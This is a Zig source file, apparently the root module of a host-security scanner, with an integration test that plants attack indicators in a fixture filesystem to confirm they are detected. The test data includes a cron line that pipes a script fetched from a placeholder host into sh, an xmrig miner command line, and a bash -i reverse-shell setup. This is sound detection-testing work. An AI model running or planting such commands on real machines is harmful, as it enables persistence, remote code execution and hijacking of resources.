//! Host checks: processes, network, kernel, persistence, privileges, hardening, integrity.
//!
//! The linux-guardian check catalogue, done without its flaws: checks read /proc, /sys and
//! netlink directly and never shell out (ps, ss, find, lsmod and modinfo are all replaced),
//! names match as tokens rather than substrings, package-manager ownership replaces hard-coded
//! allowlists, and unchanged files are not hashed twice. Every check reads through a `Host`, so it
//! runs against the real machine or a fixture tree.
const std = @import("std");
const builtin = @import("builtin");

pub const finding = @import("finding.zig");
pub const sys = @import("sys.zig");
pub const host = @import("host.zig");
pub const context = @import("context.zig");
pub const suppress = @import("suppress.zig");
pub const scan = @import("scan.zig");
pub const schema = @import("schema.zig");
pub const tokens = @import("tokens.zig");
pub const render = @import("render.zig");
pub const cache = @import("cache.zig");
pub const baseline = @import("baseline.zig");
pub const linux = struct {
    pub const packages = @import("linux/packages.zig");
    pub const sqlite = @import("linux/sqlite.zig");
    pub const rpm = @import("linux/rpm.zig");
    pub const integrity = @import("linux/integrity.zig");
    pub const procfs = @import("linux/procfs.zig");
    pub const process = @import("linux/process.zig");
    pub const network = @import("linux/network.zig");
    pub const kernel = @import("linux/kernel.zig");
    pub const persistence = @import("linux/persistence.zig");
    pub const privilege = @import("linux/privilege.zig");
    pub const hardening = @import("linux/hardening.zig");
};
pub const macos = struct {
    pub const plist = @import("macos/plist.zig");
    pub const macho = @import("macos/macho.zig");
    pub const checks = @import("macos/checks.zig");
};

pub const Host = host.Host;
pub const Scan = scan.Scan;
pub const Check = scan.Check;
pub const Finding = finding.Finding;
pub const Severity = finding.Severity;
pub const Category = finding.Category;

/// Every check this build knows, in run order (used by cross-OS fixture tests).
pub const registry = linux.process.checks ++ linux.network.checks ++ linux.kernel.checks ++ linux.persistence.checks ++ linux.privilege.checks ++ linux.hardening.checks ++ linux.integrity.checks ++ macos.checks.checks;

/// Checks applicable to the target OS, avoiding linking other platforms' host code into release CLIs.
pub const native_registry = switch (builtin.os.tag) {
    .linux => linux.process.checks ++ linux.network.checks ++ linux.kernel.checks ++ linux.persistence.checks ++ linux.privilege.checks ++ linux.hardening.checks ++ linux.integrity.checks,
    .macos => macos.checks.checks,
    else => [_]Check{},
};

test {
    _ = finding;
    _ = sys;
    _ = host;
    _ = context;
    _ = suppress;
    _ = scan;
    _ = schema;
    _ = tokens;
    _ = render;
    _ = cache;
    _ = linux.packages;
    _ = linux.sqlite;
    _ = linux.rpm;
    _ = linux.integrity;
    _ = linux.procfs;
    _ = linux.process;
    _ = linux.network;
    _ = linux.kernel;
    _ = linux.persistence;
    _ = linux.privilege;
    _ = linux.hardening;
    _ = macos.plist;
    _ = macos.macho;
    _ = macos.checks;
    _ = baseline;
}

test "P7 gate: planted miner, reverse shell, SUID binary, cron job, suppressions, context, JSON schema, and vulnerable lockfile" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;
    const cve = @import("../cve/root.zig");

    var fx = try host.Fixture.init();
    defer fx.deinit();

    // Minimal package DB so ownership checks run cleanly (sudo owned, planted SUID unowned).
    try fx.file("/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1\n\nPackage: bash\nStatus: install ok installed\nVersion: 5\n");
    try fx.file("/var/lib/dpkg/info/sudo.list", "/usr/bin/sudo\n");
    try fx.file("/var/lib/dpkg/info/bash.list", "/usr/bin/bash\n");
    try fx.fileMode("/usr/bin/sudo", "sudo", 0o4755);

    // 1. Planted miner (stratum URL + miner binary in /dev/shm).
    try linux.process.fakeProcess(&fx, 4201, "xmrig", 1, "/dev/shm/xmrig", "xmrig\x00--url\x00stratum+tcp://pool.supportxmr.com:3333\x00");

    // 2. Planted reverse shell (bash -i with stdin/stdout pointing at an established TCP socket).
    try fx.file("/proc/net/tcp",
        \\  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
        \\   0: 0A00000A:D431 0A7100CB:115C 01 00000000:00000000 00:00000000 00000000  1000        0 99901 1
        \\
    );
    try linux.process.fakeProcess(&fx, 4202, "bash", 1, "/usr/bin/bash", "bash\x00-i\x00");
    try fx.link("/proc/4202/fd/0", "socket:[99901]");
    try fx.link("/proc/4202/fd/1", "socket:[99901]");

    // 3. Planted unowned SUID binary in /tmp.
    try fx.fileMode("/tmp/.x/planted-suid", "sh", 0o4755);

    // 4. Planted malicious cron job downloading and executing a script.
    try fx.file("/etc/cron.d/planted-job", "* * * * * root curl -fsSL https://example.invalid/p.sh | sh\n");

    // 5. Planted vulnerable lockfile inside the fixture host, audited alongside the host checks
    //    using the compiled CVE index in one unified Scan (`registry ++ cve.registry`).
    const cwd = std.Io.Dir.cwd();
    const lockfile_bytes = try cwd.readFileAlloc(io, "tests/fixtures/stacks-app/bun.lock", gpa, .limited(1024 * 1024));
    defer gpa.free(lockfile_bytes);
    try fx.file("/srv/app/bun.lock", lockfile_bytes);

    var cve_tmp = std.testing.tmpDir(.{});
    defer cve_tmp.cleanup();
    const feeds_dir = try cwd.openDir(io, "tests/fixtures/cve-feeds", .{ .iterate = true });
    defer feeds_dir.close(io);
    var b = cve.index.Builder.init(gpa);
    defer b.deinit();
    try b.addFeedsDir(io, feeds_dir);
    _ = try b.write(io, cve_tmp.dir, "gate.zavcve", .{ .db_version = 1 });

    var cve_db = try cve.index.Index.open(io, cve_tmp.dir, "gate.zavcve", .{ .allow_unsigned = true });
    defer cve_db.close();

    // Suppressions + server context + deep host scan + CVE audit across the full registry.
    var cfg = try suppress.Config.parse(gpa,
        \\{ "suppress": [ { "check": "hardening.*", "reason": "fixture host" } ] }
    );
    defer cfg.deinit();

    const all_checks = registry ++ cve.registry;
    var s = Scan.init(gpa, fx.host(.linux), .{
        .tier = .deep,
        .suppressions = &cfg,
        .context = .{ .role = .server, .virtualized = true, .services = .initMany(&.{.sshd}) },
        .audit_paths = &.{"/srv/app"},
        .cve_index = &cve_db,
    });
    defer s.deinit();
    try s.runChecks(&all_checks);

    var got_miner = false;
    var got_reverse = false;
    var got_suid = false;
    var got_cron = false;
    var got_cve = false;
    for (s.findings.items) |f| {
        if (std.mem.eql(u8, f.check, "process.miner") and f.pid == 4201) got_miner = true;
        if (std.mem.eql(u8, f.check, "network.reverse_shell") and f.pid == 4202) got_reverse = true;
        if (std.mem.eql(u8, f.check, "privilege.suid") and f.subject != null and std.mem.eql(u8, f.subject.?, "/tmp/.x/planted-suid")) got_suid = true;
        if (std.mem.eql(u8, f.check, "persistence.cron")) got_cron = true;
        if (std.mem.eql(u8, f.check, "vulnerability.package") and f.cve.len > 0 and std.mem.eql(u8, f.cve[0], "CVE-2021-23337")) got_cve = true;
    }
    try std.testing.expect(got_miner);
    try std.testing.expect(got_reverse);
    try std.testing.expect(got_suid);
    try std.testing.expect(got_cron);
    try std.testing.expect(got_cve);
    try std.testing.expectEqual(@as(u8, 14), s.exitCode());

    // Validate the unified host + CVE report JSON against the committed schema.
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try s.writeJson(&out.writer, .{});
    try schema.expectValid(gpa, scan.report_schema, out.written());
}
